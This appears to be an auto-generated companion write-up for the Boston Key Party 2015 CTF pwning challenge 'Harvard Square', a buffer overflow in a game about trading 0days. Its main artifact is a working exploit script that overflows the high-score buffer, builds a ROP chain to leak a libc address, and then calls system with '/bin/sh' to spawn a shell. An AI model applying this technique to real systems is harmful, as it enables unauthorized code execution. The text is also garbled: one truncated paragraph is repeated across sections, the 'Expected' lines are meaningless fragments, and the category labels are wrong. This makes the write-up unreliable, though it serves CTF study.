# Boston Key Party CTF 2015: Harvard Square

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BCAE1E7862345D3A`
> Repository: ctfs/write-ups-2015
> Original path: boston-key-party-2015/pwning/harvard-square/README.md
> Source: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/boston-key-party-2015/pwning/harvard-square/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Boston Key Party 2015
**Difficulty:** 

## Description

by 0xddaa The problem is a game about transcation of 0days. We can enter the password and cheat the game, but it's useless. The game print the message: Welcome to 0day Warz - The goal of the game is to get the $100M USD by the end of the game. You have been given a loan of $2000, with some high interest rate of 25% a day! The programe for the goal of game: So we must find another vulunerbility. In fact, there is a bof when play_game() starting. It cannot overflow to return address, but we can use it to change function pointers. :D The programe use simple-gc. (https://github.com/dhamidi/simple-gc/) It's create two garbage-collectors and put function pointer exploit_free and string_free to gc.

## Concept

by 0xddaa The problem is a game about transcation of 0days. We can enter the password and cheat the game, but it's useless. The game print the message: Welcome to 0day Warz - The goal of the game is to get the $100M USD by the end of the game. You have been given a loan of $2000, with some high interest rate of 25% a day! The programe for the goal of game: So we must find another vulunerbility. In fact, there is a bof when play_game() starting. It cannot overflow to return address, but we can use it to change function pointers. :D The programe use simple-gc. (https://github.com/dhamidi/simple-gc/) It's create two garbage-collectors and put function pointer exploit_free and string_free to gc.

## Objective

Reproduce the documented solution for Boston Key Party CTF 2015: Harvard Square and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Tools

gdb

## Phases

### analysis: Write-up

by 0xddaa The problem is a game about transcation of 0days. We can enter the password and cheat the game, but it's useless. The game print the message: Welcome to 0day Warz - The goal of the game is to get the $100M USD by the end of the game. You have been given a loan of $2000, with some high interest rate of 25% a day! The programe for the goal of game: So we must find another vulunerbility. In fact, there is a bof when play_game() starting. It cannot overflow to return address, but we can us

Documented artifact:
void play_game() {
    ...
    if (owed == 0.0) {
        if (money > 9999999)
      action_hiscore();
    }
  ...
}
void action_hiscore() {
    char buf[268];
  ....
  read(0, buf, 0x400);
  ...
}

**Expected:** return address, but we can use it to change function pointers.

### analysis: Write-up (command 2)

by 0xddaa The problem is a game about transcation of 0days. We can enter the password and cheat the game, but it's useless. The game print the message: Welcome to 0day Warz - The goal of the game is to get the $100M USD by the end of the game. You have been given a loan of $2000, with some high interest rate of 25% a day! The programe for the goal of game: So we must find another vulunerbility. In fact, there is a bof when play_game() starting. It cannot overflow to return address, but we can us

Documented artifact:
arg1 => rdi
arg2 => rsi
arg3 => rdx
...

**Expected:** return address, but we can use it to change function pointers.

### analysis: Write-up (command 3)

by 0xddaa The problem is a game about transcation of 0days. We can enter the password and cheat the game, but it's useless. The game print the message: Welcome to 0day Warz - The goal of the game is to get the $100M USD by the end of the game. You have been given a loan of $2000, with some high interest rate of 25% a day! The programe for the goal of game: So we must find another vulunerbility. In fact, there is a bof when play_game() starting. It cannot overflow to return address, but we can us

Documented artifact:
# leak address
raw_input("wait gdb")
read_until("name? ")
pop_rdi = up64("402fc3")
got = up64("605061")
put = up64("400cd0")
payload = "a"*280 + pop_rdi + got + put + bof
send_line(payload)
read_until("...-'\"\n")
read_until("!\n")

# get leak and count libc
leak = read_line().strip()[::-1].encode("hex")
base = int(leak+"00", 16) - 0x54400
system = hex(base + 0x46640)[2:]
system = up64(system)
binsh = hex(base + 0x17d87b)[2:]

# get and shell out
read_until("name? ")
buf = up64("605800")
payload = "a"*280 + pop_rdi + up64(binsh) + system
send_line(payload)
read_until("!\n")

t.interact()

**Expected:** return address, but we can use it to change function pointers.

## Source

- Repository: `ctfs/write-ups-2015`
- Path: `boston-key-party-2015/pwning/harvard-square/README.md`
- Commit: `172d7cf5cfc238804e127e299868365bec1c19ee`
- URL: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/boston-key-party-2015/pwning/harvard-square/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
